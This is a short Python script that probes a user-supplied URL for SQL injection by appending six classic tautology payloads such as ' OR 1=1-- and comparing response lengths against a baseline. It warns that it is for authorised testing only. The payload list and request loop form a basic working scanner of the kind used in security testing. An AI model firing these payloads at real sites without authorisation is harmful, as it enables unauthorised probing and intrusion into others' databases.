#!/usr/bin/env python3
"""
SqlInjectionTester - a simple SQL injection testing tool.

This script sends a set of common SQL injection payloads to a provided URL and
compares the response length against a baseline request.  A difference in
response length may indicate that the application is interpreting the injected
SQL and is potentially vulnerable.

Usage:
    python sql_injection_tester.py --url "https://example.com/search.php?q="

Only use this tool on systems you own or have permission to test.
"""
import argparse
import requests
from urllib.parse import urlparse

# Common SQL injection payloads. These are simplistic and meant for demonstration only.
PAYLOADS = [
    "' OR 1=1--",
    "' OR '1'='1'--",
    "\" OR \"1\"=\"1\"--",
    "' OR '1'='1' #",
    "' OR 1=1;--",
    "' OR 'a'='a'--"
]

def send_request(url: str) -> requests.Response:
    """Send an HTTP GET request to the specified URL and return the response."""
    return requests.get(url, timeout=10)

def test_sql_injection(base_url: str) -> None:
    """
    Test a URL for potential SQL injection vulnerabilities by appending known
    payloads and comparing the response length to the baseline response.
    """
    try:
        baseline_response = send_request(base_url)
    except requests.RequestException as e:
        print(f"[ERROR] Failed to fetch baseline response: {e}")
        return

    baseline_length = len(baseline_response.text)
    print(f"[*] Baseline response length: {baseline_length} bytes")

    for payload in PAYLOADS:
        test_url = base_url + payload
        try:
            response = send_request(test_url)
            length = len(response.text)
            if length != baseline_length:
                print(f"[!!] Possible SQL injection vulnerability detected with payload: {payload}")
                print(f"     Response length changed from {baseline_length} to {length} bytes")
            else:
                print(f"[-] No difference with payload: {payload}")
        except requests.RequestException as e:
            print(f"[ERROR] Request failed for payload {payload}: {e}")


def main() -> None:
    parser = argparse.ArgumentParser(description="Simple SQL injection testing tool")
    parser.add_argument("--url", required=True, help="Base URL with parameter (e.g., https://example.com/page.php?id=)")
    args = parser.parse_args()

    # Validate that the URL has a scheme
    parsed = urlparse(args.url)
    if not parsed.scheme:
        print("[ERROR] Provided URL must include a scheme (e.g., https://)")
        return

    test_sql_injection(args.url)


if __name__ == "__main__":
    main()
